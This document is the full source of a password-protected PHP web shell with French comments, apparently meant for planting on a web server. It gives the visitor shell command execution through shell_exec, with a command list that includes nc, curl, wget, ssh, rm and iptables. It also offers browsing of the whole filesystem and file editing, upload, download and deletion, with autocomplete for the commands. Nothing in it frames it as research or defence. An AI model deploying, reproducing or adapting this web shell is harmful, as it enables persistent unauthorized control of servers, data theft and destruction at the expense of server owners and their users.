<?php
session_start();
date_default_timezone_set('UTC');
define('AUTH_PASSWORD', '66145276'); // change le mot de passe
define('SCRIPT_DIR', __DIR__); // Répertoire du script

// Vérification d'authentification
if (!isset($_SESSION['auth'])) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['password'])) {
        if ($_POST['password'] === AUTH_PASSWORD) {
            $_SESSION['auth'] = true;
            header('Location: '.$_SERVER['PHP_SELF']);
            exit;
        } else {
            $error = "Mot de passe incorrect.";
        }
    }
    echo '<!DOCTYPE html><html><head><title>Login - </title>
    <style>
    body { background: black; color: #33ff33; font-family: monospace; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
    form { background: #111; padding: 30px; border: 1px solid #33ff33; width: 300px; }
    input[type=password], input[type=submit] {
        background: black; color: #33ff33; border: 1px solid #33ff33;
        padding: 10px; width: 100%; margin-top: 10px;
    }
    </style></head><body>
    <form method="POST">
        <h2> PHP FILE</h2>
        <input type="password" name="password" placeholder="Mot de passe" required>
        <input type="submit" value="Entrer">
        '.(isset($error) ? "<p style=\"color:red;\">$error</p>" : "").'
    </form></body></html>';
    exit;
}

// Gestion du répertoire courant
if (!isset($_SESSION['current_dir'])) {
    $_SESSION['current_dir'] = SCRIPT_DIR;
}

// Changement de répertoire
if (isset($_GET['dir'])) {
    $new_dir = realpath($_SESSION['current_dir'] . '/' . $_GET['dir']);
    if ($new_dir && is_dir($new_dir)) {
        $_SESSION['current_dir'] = $new_dir;
        header('Location: '.strtok($_SERVER["REQUEST_URI"], '?'));
        exit;
    }
}

// Retour au répertoire parent
if (isset($_GET['parent'])) {
    $parent_dir = realpath($_SESSION['current_dir'] . '/..');
    if ($parent_dir && is_dir($parent_dir)) {
        $_SESSION['current_dir'] = $parent_dir;
        header('Location: '.strtok($_SERVER["REQUEST_URI"], '?'));
        exit;
    }
}

// Retour au répertoire du script
if (isset($_GET['home'])) {
    $_SESSION['current_dir'] = SCRIPT_DIR;
    header('Location: '.strtok($_SERVER["REQUEST_URI"], '?'));
    exit;
}

// Édition de fichier
if (isset($_GET['edit'])) {
    $file_to_edit = basename($_GET['edit']);
    $file_path = $_SESSION['current_dir'] . '/' . $file_to_edit;
    
    if (file_exists($file_path) && is_file($file_path) && is_writable($file_path)) {
        // Sauvegarde du fichier
        if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['file_content'])) {
            if (file_put_contents($file_path, $_POST['file_content'])) {
                $output = "Fichier '$file_to_edit' sauvegardé avec succès.";
                header('Location: '.strtok($_SERVER["REQUEST_URI"], '?'));
                exit;
            } else {
                $output = "Erreur lors de la sauvegarde du fichier.";
            }
        }
        
        // Affichage de l'éditeur
        $file_content = htmlspecialchars(file_get_contents($file_path));
        echo '<!DOCTYPE html><html><head><title>Éditer - '.$file_to_edit.'</title>
        <style>
        body { background: black; color: #33ff33; font-family: monospace; padding: 20px; }
        textarea { 
            background: #111; color: #33ff33; border: 1px solid #33ff33; 
            width: 100%; height: 400px; padding: 10px; font-family: monospace;
        }
        input[type=submit] { 
            background: black; color: #33ff33; border: 1px solid #33ff33; 
            padding: 10px; margin-top: 10px; cursor: pointer;
        }
        .editor-header { margin-bottom: 15px; }
        .back-link { color: #33ff33; text-decoration: none; margin-right: 20px; }
        </style></head>
        <body>
        <div class="editor-header">
            <a href="'.strtok($_SERVER["REQUEST_URI"], '?').'" class="back-link">← Retour</a>
            <h2>Édition de: '.htmlspecialchars($file_to_edit).'</h2>
        </div>
        <form method="POST">
            <textarea name="file_content" required>'.$file_content.'</textarea><br>
            <input type="submit" value="💾 Sauvegarder">
        </form>
        </body></html>';
        exit;
    } else {
        $output = "Fichier non trouvé ou non accessible en écriture.";
    }
}

// Liste blanche de commandes
$allowed_cmds = ['ls','id','pwd','whoami','cat','echo','df','top','ps','uptime','netstat','ifconfig','ip','who','last','chmod','chown','ping','curl','wget','find','grep','tar','zip','unzip','rmdir','rm','mkdir','cp','mv','uname','nc','telnet','ssh','history','lsblk','mount','umount','iptables','fuser','basename','cd'];

function is_valid_command($cmd) {
    global $allowed_cmds;
    $parts = explode(" ", trim($cmd));
    $base_cmd = strtok($parts[0], ';|&'); // Empêche les commandes multiples
    return in_array($base_cmd, $allowed_cmds);
}

if (!isset($_SESSION['history'])) {
    $_SESSION['history'] = [];
}

$output = "";
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['cmd'])) {
    $cmd = trim($_POST['cmd']);
    if (is_valid_command($cmd)) {
        // Sauvegarder le répertoire courant avant d'exécuter la commande
        $old_cwd = getcwd();
        chdir($_SESSION['current_dir']);
        
        $exec = shell_exec(escapeshellcmd($cmd) . " 2>&1");
        $output = htmlspecialchars($exec ?: "Aucune sortie.");
        array_push($_SESSION['history'], ['time' => date("H:i:s"), 'cmd' => htmlspecialchars($cmd), 'output' => $output]);
        // Limiter l'historique à 50 entrées
        if (count($_SESSION['history']) > 50) {
            array_shift($_SESSION['history']);
        }
        
        // Restaurer le répertoire de travail original
        chdir($old_cwd);
    } else {
        $output = "Commande non autorisée.";
    }
}

// Téléchargement
if (isset($_GET['download'])) {
    $file = basename($_GET['download']);
    $file_path = $_SESSION['current_dir'] . '/' . $file;
    if (file_exists($file_path) && is_file($file_path)) {
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($file).'"');
        header('Content-Length: ' . filesize($file_path));
        readfile($file_path);
        exit;
    } else {
        echo "Fichier introuvable."; exit;
    }
}

// Suppression de fichier
if (isset($_POST['delete_file']) && !empty($_POST['delete_file'])) {
    $file = basename($_POST['delete_file']);
    $file_path = $_SESSION['current_dir'] . '/' . $file;
    if (file_exists($file_path) && is_writable($file_path)) {
        if (is_dir($file_path)) {
            if (rmdir($file_path)) {
                $output = "Dossier '$file' supprimé.";
            } else {
                $output = "Erreur lors de la suppression du dossier '$file'. Le dossier doit être vide.";
            }
        } else {
            if (unlink($file_path)) {
                $output = "Fichier '$file' supprimé.";
            } else {
                $output = "Erreur lors de la suppression du fichier '$file'.";
            }
        }
    } else {
        $output = "Fichier/Dossier '$file' non trouvé ou non accessible.";
    }
}

// Upload de fichier
if (isset($_FILES['upload_file']) && $_FILES['upload_file']['error'] === UPLOAD_ERR_OK) {
    $target = $_SESSION['current_dir'] . '/' . basename($_FILES['upload_file']['name']);
    if (move_uploaded_file($_FILES['upload_file']['tmp_name'], $target)) {
        $output = "Fichier uploadé : " . basename($_FILES['upload_file']['name']);
    } else {
        $output = "Upload échoué. Vérifiez les permissions.";
    }
}
?>
<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>PHP FILE</title>
<style>
body {
    background: black;
    color: #33ff33;
    font-family: monospace;
    padding: 20px;
    margin: 0;
}
h1 { text-shadow: 0 0 5px #33ff33; }
input, button {
    background: black;
    color: #33ff33;
    border: 1px solid #33ff33;
    padding: 8px;
    margin: 5px;
}
pre {
    background: #111;
    border: 1px solid #33ff33;
    padding: 10px;
    overflow-x: auto;
    white-space: pre-wrap;
}
.autocomplete-items {
    position: absolute;
    background-color: #111;
    border: 1px solid #33ff33;
    z-index: 99;
    max-height: 200px;
    overflow-y: auto;
}
.autocomplete-items div {
    padding: 10px;
    cursor: pointer;
    color: #33ff33;
}
.autocomplete-active {
    background-color: #33ff33;
    color: black;
}
ul {
    list-style-type: none;
    padding: 0;
}
li {
    padding: 5px 0;
}
.navigation {
    margin-bottom: 15px;
    padding: 10px;
    background: #111;
    border: 1px solid #33ff33;
}
.current-dir {
    margin-bottom: 10px;
    font-weight: bold;
}
.nav-links {
    margin-top: 5px;
}
.nav-links a {
    color: #33ff33;
    text-decoration: none;
    margin-right: 15px;
    padding: 5px;
    border: 1px solid #33ff33;
}
.nav-links a:hover {
    background: #33ff33;
    color: black;
}
.file-actions {
    margin-left: 10px;
}
.file-actions a {
    color: #33ff33;
    text-decoration: none;
    margin: 0 5px;
    padding: 2px 5px;
    border: 1px solid #33ff33;
    font-size: 12px;
}
.file-actions a:hover {
    background: #33ff33;
    color: black;
}
</style>
</head>
<body>
<h1>PHP FILE</h1>

<!-- Navigation -->
<div class="navigation">
    <div class="current-dir">📂 Répertoire courant: <?= htmlspecialchars($_SESSION['current_dir']) ?></div>
    <div class="nav-links">
        <?php if ($_SESSION['current_dir'] !== SCRIPT_DIR) : ?>
            <a href="?home=1">🏠 Retour au répertoire du script</a>
        <?php endif; ?>
        <?php if ($_SESSION['current_dir'] !== '/') : ?>
            <a href="?parent=1">⬆️ Répertoire parent</a>
        <?php endif; ?>
    </div>
</div>

<!-- Terminal de commande -->
<form method="POST" autocomplete="off">
    <input type="text" name="cmd" id="cmdInput" placeholder="Commande shell..." required>
    <input type="submit" value="Exécuter">
</form>

<!-- Upload -->
<form method="POST" enctype="multipart/form-data">
    <input type="file" name="upload_file">
    <input type="submit" value="Uploader">
</form>

<!-- Suppression -->
<form method="POST">
    <input type="text" name="delete_file" placeholder="Nom du fichier/dossier à supprimer">
    <input type="submit" value="Supprimer">
</form>

<!-- Résultat -->
<?php if (!empty($output)): ?>
    <h3>Résultat :</h3>
    <pre><?= $output ?></pre>
<?php endif; ?>

<!-- Liste fichiers -->
<h3>📂 Contenu du répertoire :</h3>
<ul>
<?php
// Ajouter le lien vers le répertoire parent si ce n'est pas la racine
if ($_SESSION['current_dir'] !== '/'): ?>
    <li>📁 <a href="?parent=1" style="color: #33ff33;">..</a> — Répertoire parent</li>
<?php endif;

foreach (scandir($_SESSION['current_dir']) as $f):
    if ($f === ".") continue;
    $file_path = $_SESSION['current_dir'] . '/' . $f;
    $filetype = is_dir($file_path) ? "📁" : "📄";
?>
    <li><?= $filetype ?> 
        <?php if (is_dir($file_path)): ?>
            <a href="?dir=<?= urlencode($f) ?>" style="color: #33ff33;"><?= htmlspecialchars($f) ?></a>
        <?php else: ?>
            <?= htmlspecialchars($f) ?>
            <span class="file-actions">
                <a href="?edit=<?= urlencode($f) ?>">✏️ Éditer</a>
                <a href="?download=<?= urlencode($f) ?>">📥 Télécharger</a>
            </span>
        <?php endif; ?>
    </li>
<?php endforeach; ?>
</ul>

<!-- Historique -->
<h3>🕘 Historique :</h3>
<?php foreach (array_reverse($_SESSION['history']) as $entry): ?>
    <div><strong>[<?= $entry['time'] ?>] $ <?= $entry['cmd'] ?></strong></div>
    <pre><?= $entry['output'] ?></pre>
<?php endforeach; ?>

<!-- Autocomplétion -->
<script>
const allowed = <?= json_encode($allowed_cmds) ?>;
const input = document.getElementById("cmdInput");
let currentFocus = -1;

input.addEventListener("input", function() {
    closeAllLists();
    if (!this.value) return false;
    const list = document.createElement("div");
    list.setAttribute("class", "autocomplete-items");
    this.parentNode.appendChild(list);
    allowed.forEach(cmd => {
        if (cmd.toLowerCase().startsWith(this.value.toLowerCase())) {
            const item = document.createElement("div");
            item.innerHTML = "<strong>" + cmd.substr(0, this.value.length) + "</strong>" + cmd.substr(this.value.length);
            item.innerHTML += "<input type='hidden' value='" + cmd + "'>";
            item.onclick = function() {
                input.value = this.getElementsByTagName("input")[0].value;
                closeAllLists();
            };
            list.appendChild(item);
        }
    });
});

input.addEventListener("keydown", function(e) {
    let items = document.querySelectorAll(".autocomplete-items div");
    if (e.key === "ArrowDown") { currentFocus++; setActive(items); }
    else if (e.key === "ArrowUp") { currentFocus--; setActive(items); }
    else if (e.key === "Enter" && currentFocus > -1) {
        e.preventDefault();
        if (currentFocus > -1 && items) items[currentFocus].click();
    }
});

function setActive(x) {
    if (!x) return;
    removeActive(x);
    if (currentFocus >= x.length) currentFocus = 0;
    if (currentFocus < 0) currentFocus = x.length - 1;
    x[currentFocus].classList.add("autocomplete-active");
}
function removeActive(x) {
    for (let i = 0; i < x.length; i++) x[i].classList.remove("autocomplete-active");
}
function closeAllLists(elmnt) {
    const items = document.getElementsByClassName("autocomplete-items");
    for (let i = 0; i < items.length; i++) {
        if (elmnt != items[i] && elmnt != input) items[i].parentNode.removeChild(items[i]);
    }
}
document.addEventListener("click", function (e) { closeAllLists(e.target); });
</script>
</body>
</html>
